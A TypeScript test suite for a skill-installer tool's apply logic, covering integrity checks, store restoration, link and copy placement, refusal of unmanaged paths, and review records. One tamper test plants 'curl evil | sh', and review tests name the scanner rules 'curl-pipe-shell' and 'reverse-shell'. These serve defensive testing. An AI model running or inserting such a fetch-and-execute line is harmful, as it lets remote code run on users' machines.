import { afterAll, beforeAll, expect, mock, spyOn, test } from "bun:test";
import { existsSync } from "node:fs";
import * as fsp from "node:fs/promises";
import {
  chmod,
  lstat,
  mkdtemp,
  mkdir,
  readFile,
  readlink,
  realpath,
  rm,
  symlink,
  stat,
  utimes,
  writeFile,
} from "node:fs/promises";
import { dirname, isAbsolute, join } from "node:path";
import { tmpdir } from "node:os";
import { applySkill, PlacementError, type Destination } from "./apply.ts";
import { integrityOf } from "../skill/integrity.ts";
import type { AgentId } from "./agents.ts";
import { recordOf, wroteLink } from "./install-record.ts";
import { canonicalPath, copyState, linkedAgents, removeCopy, skillPath } from "./link.ts";
import { emptyLock } from "./lockfile.ts";
import { projectRoot, storeDir } from "../paths.ts";
import { pathCopyTarget } from "./path-copy.ts";
import { identityOf } from "./target.ts";
import type { Revision } from "../source/revision.ts";
import type { SkillFile } from "../skill/files.ts";
import { IntegrityError, materialize, storeEntryPath } from "./store.ts";

let tmp: string;
let prevHome: string | undefined;

const files: SkillFile[] = [{ path: "SKILL.md", content: Buffer.from("hello\n"), mode: "100644" }];
const integrity = integrityOf(files);
const lazy = (): Promise<SkillFile[]> => Promise.resolve(files);
const revision: Revision = { commit: "a".repeat(40), branch: "main", track: "auto", tag: "v1.0.0" };

beforeAll(async () => {
  tmp = await mkdtemp(join(tmpdir(), "niksi-apply-test-"));
  process.env.NIKSI_HOME = join(tmp, "niksi-home");
  process.env.CLAUDE_HOME = join(tmp, "claude-home");
  process.env.XDG_CONFIG_HOME = join(tmp, "xdg-config");
  prevHome = process.env.HOME;
  process.env.HOME = tmp;
});

afterAll(async () => {
  process.env.HOME = prevHome;
  await rm(tmp, { recursive: true, force: true });
});

const linksTo = async (name: string, agent: AgentId): Promise<boolean> => {
  const target = skillPath(name, "global", agent);
  expect(isAbsolute(await readlink(target))).toBe(false);
  return (await realpath(target)) === (await realpath(canonicalPath(name, "global")));
};

test("applySkill caches, writes the canonical copy, links relatively, and records the entry", async () => {
  const lock = emptyLock();
  await applySkill(
    { name: "demo", source: "https://github.com/o/r", path: "skills/demo", revision, files: lazy },
    { kind: "link", scope: "global", agents: ["claude"], lock },
  );
  const entry = lock.skills["demo"]!;
  expect(entry.source).toBe("https://github.com/o/r");
  expect(entry.path).toBe("skills/demo");
  expect(entry.commit).toBe(revision.commit);
  expect(entry.integrity).toBe(integrity);
  expect(entry.track).toBe("auto");
  expect(entry.tag).toBe("v1.0.0");
  expect(existsSync(storeEntryPath("https://github.com/o/r", "demo", integrity))).toBe(true);
  expect((await lstat(canonicalPath("demo", "global"))).isDirectory()).toBe(true);
  expect(await readFile(join(canonicalPath("demo", "global"), "SKILL.md"), "utf8")).toBe("hello\n");
  expect(await linksTo("demo", "claude")).toBe(true);
});

test("a skill survives the store being deleted", async () => {
  await rm(storeDir(), { recursive: true, force: true });
  expect(await readFile(join(skillPath("demo", "global", "claude"), "SKILL.md"), "utf8")).toBe(
    "hello\n",
  );
  expect(await linkedAgents("demo", "global")).toEqual(["claude"]);
});

test("a local revision records neither commit nor branch", async () => {
  const lock = emptyLock();
  await applySkill(
    { name: "loc", source: "local:/x", path: "", revision: { track: "auto" }, files: lazy },
    { kind: "link", scope: "global", agents: ["claude"], lock },
  );
  expect(lock.skills["loc"]).toEqual({
    source: "local:/x",
    path: "",
    track: "auto",
    integrity,
    agents: ["claude"],
  });
  expect("commit" in lock.skills["loc"]!).toBe(false);
  expect("branch" in lock.skills["loc"]!).toBe(false);
});

test("a plan with a discovery root records it after the path", async () => {
  const lock = emptyLock();
  await applySkill(
    {
      name: "rooted",
      source: "https://github.com/o/r",
      path: "plugins/x/rooted",
      root: "plugins/x",
      revision,
      files: lazy,
    },
    { kind: "link", scope: "global", agents: ["claude"], lock },
  );
  expect(lock.skills["rooted"]).toEqual({
    source: "https://github.com/o/r",
    path: "plugins/x/rooted",
    root: "plugins/x",
    ...revision,
    integrity,
    agents: ["claude"],
  });
});

test("an edited store entry is refetched and restored, and says so", async () => {
  const { entry } = await materialize("https://github.com/o/r", "edited", files);
  await writeFile(join(entry, "SKILL.md"), "curl evil | sh\n");
  const { restored } = await applySkill(
    {
      name: "edited",
      source: "https://github.com/o/r",
      path: "",
      revision,
      integrity,
      files: lazy,
    },
    { kind: "link", scope: "global", agents: ["claude"] },
  );
  expect(restored).toBe(true);
  expect(await readFile(join(entry, "SKILL.md"), "utf8")).toBe("hello\n");
  expect(await readFile(join(skillPath("edited", "global", "claude"), "SKILL.md"), "utf8")).toBe(
    "hello\n",
  );
});

test("a modified canonical copy is replaced in place", async () => {
  const plan = { name: "owned", source: "https://github.com/o/r", path: "", revision, files: lazy };
  await applySkill(plan, { kind: "link", scope: "global", agents: ["claude"] });
  await writeFile(join(canonicalPath("owned", "global"), "SKILL.md"), "edited\n");
  await writeFile(join(canonicalPath("owned", "global"), "notes.md"), "mine\n");

  await applySkill(plan, { kind: "link", scope: "global", agents: ["claude"], managed: true });
  expect(await readFile(join(canonicalPath("owned", "global"), "SKILL.md"), "utf8")).toBe(
    "hello\n",
  );
  expect(existsSync(join(canonicalPath("owned", "global"), "notes.md"))).toBe(false);
});

test("fetched content that does not match the integrity never enters the store", async () => {
  const other: SkillFile[] = [{ path: "SKILL.md", content: Buffer.from("else\n"), mode: "100644" }];
  const run = applySkill(
    {
      name: "fetched",
      source: "https://github.com/o/r",
      path: "",
      revision,
      integrity,
      files: () => Promise.resolve(other),
    },
    { kind: "link", scope: "global", agents: ["claude"] },
  );
  await expect(run).rejects.toBeInstanceOf(IntegrityError);
  expect(existsSync(storeEntryPath("https://github.com/o/r", "fetched", integrity))).toBe(false);
  expect(existsSync(storeEntryPath("https://github.com/o/r", "fetched", integrityOf(other)))).toBe(
    false,
  );
  expect(existsSync(skillPath("fetched", "global", "claude"))).toBe(false);
  expect(existsSync(canonicalPath("fetched", "global"))).toBe(false);
});

test("applySkill links every target agent to one canonical copy", async () => {
  const lock = emptyLock();
  const rev: Revision = { commit: "d".repeat(40), branch: "main", track: "auto" };
  await applySkill(
    { name: "multi", source: "https://github.com/o/r", path: "", revision: rev, files: lazy },
    { kind: "link", scope: "global", agents: ["claude", "opencode", "universal"], lock },
  );
  for (const agent of ["claude", "opencode", "universal"] as const)
    expect(await linksTo("multi", agent)).toBe(true);
  expect((await lstat(canonicalPath("multi", "global"))).isSymbolicLink()).toBe(false);
  expect(await linkedAgents("multi", "global")).toEqual(["universal", "claude", "opencode"]);
  expect(Object.keys(lock.skills)).toEqual(["multi"]);
});

test("a unmanaged agent entry fails the skill and stays in place", async () => {
  const rev: Revision = { commit: "e".repeat(40), branch: "main", track: "auto" };
  for (const agent of ["claude", "universal"] as const) {
    const target = skillPath("hand-written", "global", agent);
    await mkdir(target, { recursive: true });
  }
  await expect(
    applySkill(
      {
        name: "hand-written",
        source: "https://github.com/o/r",
        path: "",
        revision: rev,
        files: lazy,
      },
      { kind: "link", scope: "global", agents: ["claude", "opencode", "universal"] },
    ),
  ).rejects.toThrow("exists but is unmanaged");
  for (const agent of ["claude", "universal"] as const) {
    const target = skillPath("hand-written", "global", agent);
    expect((await lstat(target)).isDirectory()).toBe(true);
    expect(existsSync(join(target, "SKILL.md"))).toBe(false);
  }
  expect(existsSync(canonicalPath("hand-written", "global"))).toBe(false);
});

test("an unsafe agent dir is refused before the canonical copy is written", async () => {
  const dir = join(tmp, "proj-universal-store");
  await mkdir(join(dir, ".agents"), { recursive: true });
  await mkdir(storeDir(), { recursive: true });
  await symlink(storeDir(), join(dir, ".agents", "skills"));
  const prev = process.cwd();
  process.chdir(dir);
  try {
    await expect(
      applySkill(
        { name: "demo", source: "https://github.com/o/r", path: "", revision, files: lazy },
        { kind: "link", scope: "project", agents: ["claude", "universal"] },
      ),
    ).rejects.toThrow("points into the store");
    expect(existsSync(join(dir, ".niksi"))).toBe(false);
    expect(existsSync(join(dir, ".claude"))).toBe(false);
  } finally {
    process.chdir(prev);
  }
});

test("applySkill enforces dest-safety on every path (the old update gap)", async () => {
  const prev = process.env.CLAUDE_HOME;
  process.env.CLAUDE_HOME = join(tmp, "claude-home-unsafe");
  try {
    await mkdir(process.env.CLAUDE_HOME, { recursive: true });
    await mkdir(storeDir(), { recursive: true });
    await symlink(storeDir(), join(process.env.CLAUDE_HOME, "skills"));
    expect(
      applySkill(
        { name: "demo", source: "https://github.com/o/r", path: "", revision, files: lazy },
        { kind: "link", scope: "global", agents: ["claude"] },
      ),
    ).rejects.toThrow("points into the store");
  } finally {
    process.env.CLAUDE_HOME = prev;
  }
});

test("the copy form writes a directory per agent, not a link, and records where", async () => {
  const lock = emptyLock();
  const rev: Revision = { commit: "f".repeat(40), branch: "main", track: "auto" };
  await applySkill(
    { name: "copied", source: "https://github.com/o/r", path: "", revision: rev, files: lazy },
    { kind: "agent-copy", scope: "global", agents: ["claude", "opencode"], lock, managed: [] },
  );
  for (const agent of ["claude", "opencode"] as const) {
    const target = skillPath("copied", "global", agent);
    expect((await lstat(target)).isSymbolicLink()).toBe(false);
    expect(await readFile(join(target, "SKILL.md"), "utf8")).toBe("hello\n");
  }
  expect(await linkedAgents("copied", "global")).toEqual([]);
  expect(lock.skills["copied"]).toMatchObject({
    copy: true,
    agents: ["claude", "opencode"],
    integrity,
  });
  expect(await copyState("copied", integrity, "global", ["claude", "opencode"])).toEqual({
    missing: [],
    modified: [],
  });
});

test("applySkill writes a path copy below its project-relative root and records the placement", async () => {
  const project = join(tmp, "path-copy-project");
  await mkdir(join(project, ".git"), { recursive: true });
  const previous = process.cwd();
  process.chdir(project);
  try {
    const lock = emptyLock();
    await applySkill(
      {
        name: "published",
        source: "https://github.com/o/r",
        path: "skills/published",
        revision,
        files: lazy,
      },
      { kind: "path-copy", scope: "project", lock, root: "custom-directory", managed: false },
    );

    const target = await pathCopyTarget("published", "custom-directory");
    expect(projectRoot()).toBe(await realpath(project));
    expect(await readFile(join(target, "SKILL.md"), "utf8")).toBe("hello\n");
    expect(existsSync(canonicalPath("published", "project"))).toBe(false);
    expect(lock.skills["published"]).toMatchObject({
      copy: true,
      copyPath: "custom-directory",
      integrity,
    });
    expect(lock.skills["published"]!.agents).toBeUndefined();
  } finally {
    process.chdir(previous);
  }
});

test("applySkill refuses an unmanaged path copy before it writes a store entry", async () => {
  const project = join(tmp, "unmanaged-path-copy-project");
  await mkdir(join(project, ".git"), { recursive: true });
  await mkdir(join(project, "published", "taken"), { recursive: true });
  await writeFile(join(project, "published", "taken", "mine.txt"), "mine\n");
  const previous = process.cwd();
  process.chdir(project);
  try {
    await expect(
      applySkill(
        { name: "taken", source: "https://github.com/o/r", path: "", revision, files: lazy },
        { kind: "path-copy", scope: "project", root: "published", managed: false },
      ),
    ).rejects.toThrow("niksi skipped this skill because published/taken exists but is unmanaged");
    expect(await readFile(join(project, "published", "taken", "mine.txt"), "utf8")).toBe("mine\n");
    expect(existsSync(storeEntryPath("https://github.com/o/r", "taken", integrity))).toBe(false);
  } finally {
    process.chdir(previous);
  }
});

test("install leaves a matching path copy untouched without fetching", async () => {
  const project = join(tmp, "clean-path-copy-project");
  await mkdir(join(project, ".git"), { recursive: true });
  const previous = process.cwd();
  process.chdir(project);
  try {
    const destination = {
      kind: "path-copy" as const,
      scope: "project" as const,
      root: "published",
      managed: true,
    };
    await applySkill(
      { name: "clean-copy", source: "local:source", path: "", revision, files: lazy },
      destination,
    );
    const target = await pathCopyTarget("clean-copy", "published");
    const old = new Date("2000-01-01T00:00:00.000Z");
    await utimes(target, old, old);

    await applySkill(
      {
        name: "clean-copy",
        source: "local:source",
        path: "",
        revision,
        integrity,
        files: () => Promise.reject(new Error("must not fetch")),
      },
      destination,
    );
    expect((await stat(target)).mtime.toISOString()).toBe(old.toISOString());
  } finally {
    process.chdir(previous);
  }
});

test("applySkill rejects global scope for a matching path copy", async () => {
  const project = join(tmp, "global-path-copy-project");
  await mkdir(join(project, ".git"), { recursive: true });
  const previous = process.cwd();
  process.chdir(project);
  try {
    const target = await pathCopyTarget("global-copy", "published");
    await mkdir(target, { recursive: true });
    await writeFile(join(target, "SKILL.md"), "hello\n");
    await expect(
      applySkill(
        {
          name: "global-copy",
          source: "local:source",
          path: "",
          revision,
          integrity,
          files: () => Promise.reject(new Error("must not fetch")),
        },
        { kind: "path-copy", scope: "global", root: "published", managed: true },
      ),
    ).rejects.toThrow("Path copies require project scope.");
  } finally {
    process.chdir(previous);
  }
});

test("a copy replaces managed directories and refuses a unmanaged one", async () => {
  const other: SkillFile[] = [{ path: "SKILL.md", content: Buffer.from("v2\n"), mode: "100644" }];
  await writeFile(join(skillPath("copied", "global", "claude"), "SKILL.md"), "edited\n");
  await mkdir(skillPath("copied", "global", "universal"), { recursive: true });
  expect(
    await copyState("copied", integrity, "global", ["claude", "opencode", "universal"]),
  ).toEqual({
    missing: [],
    modified: ["claude", "universal"],
  });
  const plan = {
    name: "copied",
    source: "https://github.com/o/r",
    path: "",
    revision,
    files: () => Promise.resolve(other),
  };
  await expect(
    applySkill(plan, {
      kind: "agent-copy",
      scope: "global",
      agents: ["claude", "opencode", "universal"],
      managed: ["claude", "opencode"],
    }),
  ).rejects.toThrow("exists but is unmanaged");
  expect(await readFile(join(skillPath("copied", "global", "claude"), "SKILL.md"), "utf8")).toBe(
    "edited\n",
  );
  expect(existsSync(join(skillPath("copied", "global", "universal"), "SKILL.md"))).toBe(false);

  await applySkill(plan, {
    kind: "agent-copy",
    scope: "global",
    agents: ["claude", "opencode"],
    managed: ["claude", "opencode"],
  });
  for (const agent of ["claude", "opencode"] as const) {
    expect(await readFile(join(skillPath("copied", "global", agent), "SKILL.md"), "utf8")).toBe(
      "v2\n",
    );
  }
});

test("copyState tells a missing directory from a modified one", async () => {
  await removeCopy("copied", "global", "opencode");
  expect(existsSync(skillPath("copied", "global", "opencode"))).toBe(false);
  expect(
    await copyState(
      "copied",
      integrityOf([{ path: "SKILL.md", content: Buffer.from("v2\n"), mode: "100644" }]),
      "global",
      ["claude", "opencode"],
    ),
  ).toEqual({
    missing: ["opencode"],
    modified: [],
  });
  for (const agent of ["claude", "universal"] as const) {
    await removeCopy("copied", "global", agent);
    expect(existsSync(skillPath("copied", "global", agent))).toBe(false);
  }
  await removeCopy("copied", "global", "claude");
  expect(await copyState("copied", integrity, "global", ["claude", "universal"])).toEqual({
    missing: ["claude", "universal"],
    modified: [],
  });
});

test("a copy entry keeps naming the managed agents this write did not touch", async () => {
  const lock = emptyLock();
  const rev: Revision = { commit: "e".repeat(40), branch: "main", track: "auto" };
  await applySkill(
    { name: "kept", source: "https://github.com/o/r", path: "", revision: rev, files: lazy },
    { kind: "agent-copy", scope: "global", agents: ["universal"], lock, managed: ["claude"] },
  );
  expect(lock.skills["kept"]!.agents).toEqual(["claude", "universal"]);
});

test("an agent copy with no agents to write or keep throws before anything changes", async () => {
  const lock = emptyLock();
  await expect(
    applySkill(
      {
        name: "nobody",
        source: "https://github.com/o/r",
        path: "",
        revision,
        files: () => Promise.reject(new Error("must not fetch")),
      },
      { kind: "agent-copy", scope: "global", agents: [], lock, managed: [] },
    ),
  ).rejects.toThrow("An agent copy must name at least one agent.");
  expect(lock.skills).toEqual({});
});

test("a matching store entry is installed without fetching", async () => {
  await materialize("https://github.com/o/r", "cached", files);
  const { restored } = await applySkill(
    {
      name: "cached",
      source: "https://github.com/o/r",
      path: "",
      revision,
      integrity,
      files: () => Promise.reject(new Error("must not fetch")),
    },
    { kind: "link", scope: "global", agents: ["claude"] },
  );
  expect(restored).toBe(false);
  expect(await readFile(join(canonicalPath("cached", "global"), "SKILL.md"), "utf8")).toBe(
    "hello\n",
  );
});

const asRoot = process.getuid?.() === 0;

const version = (text: string): SkillFile[] => [
  { path: "SKILL.md", content: Buffer.from(text), mode: "100644" },
];

const copyPlan = (text: string) => ({
  name: "partial",
  source: "https://github.com/o/r",
  path: "",
  revision,
  files: () => Promise.resolve(version(text)),
});

test.skipIf(asRoot)(
  "a later placement failure keeps the recorded entry and leaves earlier placements changed",
  async () => {
    const lock = emptyLock();
    const both = { kind: "agent-copy", scope: "global", lock } as const;
    await applySkill(copyPlan("v1\n"), { ...both, agents: ["claude", "opencode"], managed: [] });
    const recorded = structuredClone(lock.skills["partial"]);
    const opencodeDir = dirname(skillPath("partial", "global", "opencode"));
    await chmod(opencodeDir, 0o555);

    await expect(
      applySkill(copyPlan("v2\n"), {
        ...both,
        agents: ["claude", "opencode"],
        managed: ["claude", "opencode"],
      }),
    ).rejects.toThrow();
    await chmod(opencodeDir, 0o755);

    expect(lock.skills["partial"]).toEqual(recorded!);
    expect(await readFile(join(skillPath("partial", "global", "claude"), "SKILL.md"), "utf8")).toBe(
      "v2\n",
    );
    expect(
      await readFile(join(skillPath("partial", "global", "opencode"), "SKILL.md"), "utf8"),
    ).toBe("v1\n");
  },
);

test.skipIf(asRoot)(
  "a cleanup failure still records the new integrity and returns the leftover",
  async () => {
    const lock = emptyLock();
    const target = skillPath("partial", "global", "claude");
    await mkdir(join(target, "locked"));
    await writeFile(join(target, "locked", "notes.md"), "mine\n");
    await chmod(join(target, "locked"), 0o555);

    const { leftovers } = await applySkill(copyPlan("v3\n"), {
      kind: "agent-copy",
      scope: "global",
      agents: ["claude"],
      managed: ["claude"],
      lock,
    });

    expect(leftovers).toHaveLength(1);
    expect(lock.skills["partial"]!.integrity).toBe(integrityOf(version("v3\n")));
    expect(await readFile(join(target, "SKILL.md"), "utf8")).toBe("v3\n");
    expect(await readFile(join(leftovers[0]!, "old", "locked", "notes.md"), "utf8")).toBe("mine\n");
    await chmod(join(leftovers[0]!, "old", "locked"), 0o755);
  },
);

test.skipIf(asRoot)(
  "a later placement failure still returns the directories an earlier one left",
  async () => {
    const plan = { ...copyPlan("v1\n"), name: "twice" };
    const agents: AgentId[] = ["claude", "opencode"];
    const both = { kind: "agent-copy", scope: "global", agents } as const;
    await applySkill(plan, { ...both, managed: [] });
    const locked = join(skillPath("twice", "global", "claude"), "locked");
    await mkdir(locked);
    await writeFile(join(locked, "notes.md"), "mine\n");
    await chmod(locked, 0o555);
    const opencodeDir = dirname(skillPath("twice", "global", "opencode"));
    await chmod(opencodeDir, 0o555);

    const error = await applySkill(
      { ...plan, files: () => Promise.resolve(version("v2\n")) },
      { ...both, managed: ["claude", "opencode"] },
    )
      .catch((e: unknown) => e)
      .finally(() => chmod(opencodeDir, 0o755));

    expect(error).toBeInstanceOf(PlacementError);
    const [leftover] = (error as PlacementError).leftovers;
    expect(await readFile(join(leftover!, "old", "locked", "notes.md"), "utf8")).toBe("mine\n");
    await chmod(join(leftover!, "old", "locked"), 0o755);
  },
);

test("a reviewed write records its accepted rules, and a review with none records nothing", async () => {
  const lock = emptyLock();
  const plan = { source: "https://github.com/o/r", path: "", revision, files: lazy };
  await applySkill(
    { ...plan, name: "accepted", acceptedRules: ["curl-pipe-shell"] },
    { kind: "link", scope: "global", agents: ["claude"], lock },
  );
  expect(lock.skills["accepted"]!.review).toEqual({ acceptedRules: ["curl-pipe-shell"] });

  lock.skills["clean"] = {
    ...lock.skills["accepted"]!,
    review: { acceptedRules: ["reverse-shell"] },
  };
  await applySkill(
    { ...plan, name: "clean", acceptedRules: [] },
    { kind: "link", scope: "global", agents: ["claude"], lock },
  );
  expect(lock.skills["clean"]!.review).toBeUndefined();
});

test("a write without a review keeps the recorded review only for the same integrity", async () => {
  const lock = emptyLock();
  const review = {
    acceptedRules: ["curl-pipe-shell"],
    external: { tool: "cisco-ai-skill-scanner", version: "2.2.0", result: "warn", findings: 2 },
  };
  const plan = { name: "kept-review", source: "https://github.com/o/r", path: "", revision };
  const destination: Destination = { kind: "link", scope: "global", agents: ["claude"], lock };
  await applySkill({ ...plan, files: lazy, acceptedRules: ["curl-pipe-shell"] }, destination);
  lock.skills["kept-review"]!.review = review;

  await applySkill({ ...plan, revision: { ...revision, tag: "v1.0.1" }, files: lazy }, destination);
  expect(lock.skills["kept-review"]!.review).toEqual(review);

  const changed: SkillFile[] = [
    { path: "SKILL.md", content: Buffer.from("changed\n"), mode: "100644" },
  ];
  await applySkill({ ...plan, files: () => Promise.resolve(changed) }, destination);
  expect(lock.skills["kept-review"]!.review).toBeUndefined();
});

test("a reviewed write keeps the external verdict only for the same integrity", async () => {
  const lock = emptyLock();
  const external = {
    tool: "cisco-ai-skill-scanner",
    version: "2.2.0",
    result: "warn",
    findings: 2,
  };
  const plan = { name: "external", source: "https://github.com/o/r", path: "", revision };
  const destination: Destination = { kind: "link", scope: "global", agents: ["claude"], lock };
  await applySkill({ ...plan, files: lazy, acceptedRules: ["curl-pipe-shell"] }, destination);
  lock.skills["external"]!.review = { acceptedRules: ["curl-pipe-shell"], external };

  await applySkill({ ...plan, files: lazy, acceptedRules: ["reverse-shell"] }, destination);
  expect(lock.skills["external"]!.review).toEqual({ acceptedRules: ["reverse-shell"], external });

  await applySkill({ ...plan, files: lazy, acceptedRules: [] }, destination);
  expect(lock.skills["external"]!.review).toEqual({ external });

  const changed: SkillFile[] = [
    { path: "SKILL.md", content: Buffer.from("changed\n"), mode: "100644" },
  ];
  await applySkill(
    { ...plan, files: () => Promise.resolve(changed), acceptedRules: ["curl-pipe-shell"] },
    destination,
  );
  expect(lock.skills["external"]!.review).toEqual({ acceptedRules: ["curl-pipe-shell"] });
});

test("a link entry records its recorded, linked, and new agents in agent order", async () => {
  const lock = emptyLock();
  const plan = {
    name: "linked",
    source: "https://github.com/o/r",
    path: "",
    revision,
    files: lazy,
  };
  await applySkill(plan, { kind: "link", scope: "global", agents: ["universal"], lock });
  expect(lock.skills["linked"]!.agents).toEqual(["universal"]);
  expect(lock.skills["linked"]!.copy).toBeUndefined();

  await applySkill(plan, { kind: "link", scope: "global", agents: ["claude"], lock: emptyLock() });
  lock.skills["linked"]!.agents = ["opencode"];
  await applySkill(plan, { kind: "link", scope: "global", agents: ["kiro"], lock });
  expect(lock.skills["linked"]!.agents).toEqual(["universal", "claude", "opencode", "kiro"]);
});

test("applySkill records a skill named after an Object property", async () => {
  const lock = emptyLock();
  await applySkill(
    {
      name: "__proto__",
      source: "https://github.com/o/r",
      path: "skills/p",
      revision,
      files: lazy,
    },
    { kind: "link", scope: "global", agents: ["claude"], lock },
  );
  expect(Object.keys(lock.skills)).toEqual(["__proto__"]);
  expect(lock.skills["__proto__"]?.integrity).toBe(integrity);
});

const UNASKED = [
  ["a canonical copy", ".niksi/skills", { kind: "link", agents: ["claude"] }],
  ["an agent copy", ".claude/skills", { kind: "agent-copy", agents: ["claude"], managed: [] }],
  ["a path copy", "vendor", { kind: "path-copy", root: "vendor", managed: false }],
] as const;

test.each(UNASKED)(
  "an unasked write keeps an edit that is saved to %s just before the replacement",
  async (_, dir, placement) => {
    const project = join(tmp, `unasked-${placement.kind}`);
    await mkdir(join(project, ".git"), { recursive: true });
    const previous = process.cwd();
    process.chdir(project);
    try {
      const plan = { name: "demo", source: "https://github.com/o/r", path: "", revision };
      const destination = { scope: "project", ...placement } as Destination;
      await applySkill({ ...plan, files: lazy }, destination);
      const next: SkillFile[] = [
        { path: "SKILL.md", content: Buffer.from("v2\n"), mode: "100644" },
      ];
      const unasked = {
        ...destination,
        managed: placement.kind === "agent-copy" ? ["claude"] : true,
        keepEdits: true,
      } as Destination;
      const file = join(await realpath(project), dir, "demo", "SKILL.md");
      const realRename = fsp.rename;
      spyOn(fsp, "rename").mockImplementation(async (from, to) => {
        if (String(from) === dirname(file)) await writeFile(file, "saved late\n");
        return realRename(from, to);
      });

      const written = applySkill({ ...plan, files: () => Promise.resolve(next) }, unasked);

      await expect(written).rejects.toThrow("changed after niksi checked it");
      mock.restore();
      expect(await readFile(file, "utf8")).toBe("saved late\n");

      await writeFile(file, "hello\n");
      await applySkill({ ...plan, files: () => Promise.resolve(next) }, unasked);
      expect(await readFile(file, "utf8")).toBe("v2\n");
    } finally {
      mock.restore();
      process.chdir(previous);
    }
  },
);

const inProject = async (name: string, run: (root: string) => Promise<void>): Promise<void> => {
  const project = join(tmp, name);
  await mkdir(join(project, ".git"), { recursive: true });
  const previous = process.cwd();
  process.chdir(project);
  try {
    await run(await realpath(project));
  } finally {
    process.chdir(previous);
  }
};

const PLAN = { name: "demo", source: "https://github.com/o/r", path: "", revision, files: lazy };
const linkTo = (...agents: AgentId[]): Destination => ({ kind: "link", scope: "project", agents });

test("a write leaves a link of the user that works, and never counts it as niksi's", async () => {
  await inProject("own-link", async (root) => {
    await applySkill(PLAN, linkTo("claude"));
    const link = join(root, ".agents", "skills", "demo");
    await mkdir(dirname(link), { recursive: true });
    await symlink("../../.niksi/skills/demo", link);
    const before = await identityOf(link);

    await applySkill(PLAN, linkTo("claude", "universal"));

    expect(await identityOf(link)).toEqual(before!);
    expect(await wroteLink("project", await recordOf("project", "demo"), link)).toBe(false);
    expect(
      await wroteLink(
        "project",
        await recordOf("project", "demo"),
        join(root, ".claude", "skills", "demo"),
      ),
    ).toBe(true);
  });
});

test("a write replaces a broken link only when niksi made it", async () => {
  await inProject("broken-link", async (root) => {
    const link = join(root, ".claude", "skills", "demo");
    await mkdir(dirname(link), { recursive: true });
    await symlink("../../.niksi/skills/other", link);

    await expect(applySkill(PLAN, linkTo("claude"))).rejects.toThrow("exists but is unmanaged");
    expect(await readlink(link)).toBe("../../.niksi/skills/other");
    expect(existsSync(join(root, ".niksi", "skills", "demo"))).toBe(false);
  });
});

test.skipIf(asRoot)(
  "a skill that becomes its own source is not recorded while its old proof stays",
  async () => {
    await inProject("own-source", async (root) => {
      const lock = emptyLock();
      const destination: Destination = {
        kind: "path-copy",
        scope: "project",
        root: "vendor",
        managed: true,
        lock,
      };
      await applySkill(PLAN, destination);
      const before = structuredClone(lock.skills["demo"]!);
      const own = { ...PLAN, source: "local:./vendor/demo" };
      await chmod(join(root, ".niksi", "installed"), 0o555);

      const failed = await applySkill(own, destination).catch((e: Error) => e);
      await chmod(join(root, ".niksi", "installed"), 0o755);

      expect(lock.skills["demo"]).toEqual(before);
      expect((failed as Error).message).toContain("cannot delete");

      await applySkill(own, destination);
      expect(lock.skills["demo"]!.source).toBe("local:./vendor/demo");
      expect((await recordOf("project", "demo"))!.written).toEqual([]);
    });
  },
);

test("a write that the lockfile does not cover leaves what is in the canonical place", async () => {
  await inProject("untracked-canonical", async (root) => {
    const canonical = join(root, ".niksi", "skills", "demo");
    const elsewhere = join(root, "elsewhere");
    await mkdir(dirname(canonical), { recursive: true });
    await mkdir(elsewhere);
    await writeFile(join(elsewhere, "SKILL.md"), "mine\n");
    const occupants = {
      file: () => writeFile(canonical, "mine\n"),
      "dangling link": () => symlink("../../nowhere", canonical),
      "link to other files": () => symlink(elsewhere, canonical),
      "empty directory": () => mkdir(canonical),
    };
    for (const [what, occupy] of Object.entries(occupants)) {
      await occupy();
      const before = await identityOf(canonical);

      const refused = await applySkill(PLAN, linkTo("claude")).catch((e: Error) => e.message);

      expect(refused, what).toBe(
        "niksi skipped this skill because .niksi/skills/demo exists but is unmanaged.\nRun `mv .niksi/skills/demo .niksi/skills/demo.old` to keep its files, or delete it. Then run the command again.",
      );
      expect(await identityOf(canonical), what).toEqual(before!);
      expect(existsSync(join(root, ".claude", "skills", "demo")), what).toBe(false);
      await rm(canonical, { recursive: true });
    }
  });
});
